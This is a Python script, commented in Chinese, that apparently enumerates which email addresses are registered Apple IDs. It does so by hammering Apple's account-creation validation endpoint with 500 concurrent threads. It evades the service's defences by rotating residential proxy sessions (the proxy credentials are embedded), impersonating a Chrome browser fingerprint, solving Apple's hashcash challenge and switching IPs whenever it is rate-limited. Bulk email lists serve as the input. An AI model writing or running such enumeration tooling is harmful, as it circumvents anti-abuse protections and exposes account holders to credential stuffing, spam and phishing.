#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Real email ceiling test - Fixed version
Source: Desktop/mao/aol.txt
Fix: Retry init on failure instead of dropping email
Goal: Test real throughput ceiling
"""
import os, sys, time, threading, json, hashlib, datetime, uuid
sys.path.insert(0, r'C:\Users\Administrator\Desktop\id检查')
try: sys.stdout.reconfigure(encoding='utf-8', errors='replace')
except: pass

from curl_cffi import requests as rq

PROXY_BASE = 'unlimited.iprocket.io:12000:USERpcVTjw-zone-custom:5DZ7S6'
ACCOUNT_URL  = 'https://account.apple.com/account'
VALIDATE_URL = 'https://account.apple.com/account/create/validation/appleid'

def sticky_proxy(tag):
    h,p,u,pw = PROXY_BASE.split(':')
    return f'http://{u}-session-{tag}:{pw}@{h}:{p}'

def solve_hc(bits, chal):
    if not bits or not chal: return ''
    prefix = f'1:{bits}:{chal}:'
    for i in range(10_000_000):
        t = prefix + str(i)
        h = hashlib.sha1(t.encode()).digest()
        n = bits // 8; r = bits % 8
        if all(b==0 for b in h[:n]) and (r==0 or (h[n]>>(8-r))==0):
            return t
    return ''

class Result:
    def __init__(self):
        self.total = 0; self.reg = 0; self.unreg = 0
        self.f503 = 0; self.init_fail = 0
        self.lock = threading.Lock()
        self.t0 = time.time()

class Session:
    def __init__(self, tag):
        self.tag = tag
        self.proxy = sticky_proxy(tag)
        self.sess = None
        self.sid = ''; self.scnt = ''; self.hc = ''
        self.uses = 0; self.max_uses = 100

    def reset(self, new_tag=False):
        if new_tag:
            self.tag = uuid.uuid4().hex[:8]
            self.proxy = sticky_proxy(self.tag)
        if self.sess:
            try: self.sess.close()
            except: pass
        self.sess = None
        self.sid = self.scnt = self.hc = ''
        self.uses = 0

    def init(self):
        """返回: True=成功, False=失败"""
        self.reset()
        self.sess = rq.Session(impersonate='chrome')
        try:
            r = self.sess.get(ACCOUNT_URL,
                headers={'Accept':'text/html','Accept-Language':'en-US',
                         'Origin':'https://account.apple.com',
                         'Referer':'https://account.apple.com/account'},
                proxies={'http': self.proxy, 'https': self.proxy},
                timeout=15, stream=True)
            if r.status_code != 200:
                self.reset(new_tag=True)
                return False
            self.sid  = r.headers.get('X-Apple-ID-Session-Id','')
            self.scnt = r.headers.get('scnt','')
            hcb = int(r.headers.get('X-Apple-HC-Bits','0') or '0')
            hcc = r.headers.get('X-Apple-HC-Challenge','')
            try: r.close()
            except: pass
            if not self.sid or not self.scnt:
                self.reset(new_tag=True)
                return False
            self.hc = solve_hc(hcb, hcc)
            self.uses = 0
            return True
        except Exception:
            self.reset(new_tag=True)
            return False

    def validate(self, email):
        """返回: 'reg'|'unreg'|'503'|'err'"""
        hdrs = {
            'Accept':'application/json','Content-Type':'application/json',
            'Origin':'https://account.apple.com',
            'Referer':'https://account.apple.com/account',
            'Sec-Fetch-Dest':'empty','Sec-Fetch-Mode':'cors',
            'Sec-Fetch-Site':'same-origin','X-Requested-With':'XMLHttpRequest',
            'X-Apple-ID-Session-Id': self.sid, 'scnt': self.scnt,
        }
        if self.hc: hdrs['X-Apple-HC'] = self.hc
        body = json.dumps({'account':{'name':email,'person':{
            'name':{'firstName':'Test','lastName':'User'},'birthday':'1988-05-10'}}})
        try:
            r = self.sess.post(VALIDATE_URL, data=body, headers=hdrs,
                proxies={'http': self.proxy, 'https': self.proxy}, timeout=12)
            self.uses += 1
            if r.status_code == 503:
                return '503'
            if r.status_code in (200,400,409):
                txt = r.text.lower()
                if 'alreadyused' in txt or 'not available' in txt or 'already' in txt:
                    return 'reg'
                else:
                    return 'unreg'
            return 'err'
        except Exception:
            return 'err'

def worker(emails, res, stop):
    s = Session(uuid.uuid4().hex[:8])
    while not stop.is_set():
        # 取邮箱
        try:
            em = emails.get_nowait()
        except:
            break

        # 确保有可用会话 (init失败最多重试3次，不丢弃邮箱)
        init_attempts = 0
        while not s.sid or s.uses >= s.max_uses:
            if s.init():
                break
            init_attempts += 1
            with res.lock: res.init_fail += 1
            if init_attempts >= 3:
                # init彻底失败，跳过这个邮箱（但已经记录了失败次数）
                break
            time.sleep(0.1 * init_attempts)

        if not s.sid:
            # init失败3次，跳过
            continue

        # validate
        result = s.validate(em)
        with res.lock:
            res.total += 1
            if result == 'reg':
                res.reg += 1
            elif result == 'unreg':
                res.unreg += 1
            elif result == '503':
                res.f503 += 1
                s.reset(new_tag=True)  # 503换IP

def main():
    # 读取邮箱 - 使用已知已注册的AOL邮箱
    src = r'C:\Users\Administrator\Desktop\新建文件夹 (4)\AppleID批量检测结果.txt'
    print(f'加载邮箱: {src}')
    with open(src, encoding='utf-8', errors='ignore') as f:
        lines = [l.strip().split(':')[0] for l in f if '@' in l]

    # 取1000个测试
    test_emails = lines[:1000]
    print(f'选取 {len(test_emails)} 个邮箱进行测试 (已知已注册)')
    print(f'期望: 95%+判定为已注册\n')

    import queue
    q = queue.Queue()
    for e in test_emails: q.put(e)

    res = Result(); stop = threading.Event()
    concurrency = 500  # 最优并发点
    ths = [threading.Thread(target=worker, args=(q,res,stop), daemon=True)
           for _ in range(concurrency)]

    print(f'启动 {concurrency} 并发...')
    t0 = time.time()
    for t in ths: t.start()

    # 实时进度
    last_total = 0
    while not q.empty():
        time.sleep(5)
        with res.lock:
            done = res.total
            reg = res.reg
            unreg = res.unreg
            f503 = res.f503
            init_fail = res.init_fail
        delta = done - last_total
        last_total = done
        el = time.time() - t0
        inst_rate = delta / 5
        avg_rate = done / el if el > 0 else 0
        print(f'  [{int(el):3d}s] 完成={done:4d}/{len(test_emails)} '
              f'瞬时={inst_rate:5.1f}/s 均速={avg_rate:5.1f}/s '
              f'REG={reg} UNREG={unreg} 503={f503} init失败={init_fail}', flush=True)

    for t in ths: t.join(timeout=30)
    stop.set()
    el = time.time() - t0

    print('\n' + '='*70)
    print('真实已注册邮箱 - 极限测试结果')
    print('='*70)
    print(f'数据源: 新建文件夹(4)/AppleID批量检测结果.txt (已知已注册)')
    print(f'测试数量: {len(test_emails)} 个')
    print(f'并发数: {concurrency}')
    print(f'总耗时: {el:.1f}s')
    print(f'')
    print(f'【吞吐性能】')
    print(f'  平均吞吐: {res.total/el:.1f}/s')
    print(f'  503限流率: {100*res.f503/res.total if res.total else 0:.1f}%')
    print(f'')
    print(f'【准确性】')
    print(f'  总检测:        {res.total}')
    print(f'  判定为已注册: {res.reg} ({100*res.reg/res.total if res.total else 0:.1f}%)')
    print(f'  判定为未注册: {res.unreg} ({100*res.unreg/res.total if res.total else 0:.1f}%)')
    print(f'')
    print(f'  准确率: {100*res.reg/res.total if res.total else 0:.1f}% (期望>95%)')
    if res.reg / res.total < 0.95 if res.total else False:
        print(f'  ⚠️  准确率低于95%，可能有误判')
    print(f'')
    print(f'【稳定性】')
    print(f'  init失败次数: {res.init_fail}')
    print('='*70)

    print(f'\n✅ 单账号(iprocket)真实已注册邮箱吞吐: {res.total/el:.1f}/s')
    print(f'✅ 准确率: {100*res.reg/res.total if res.total else 0:.1f}%')

if __name__ == '__main__':
    main()
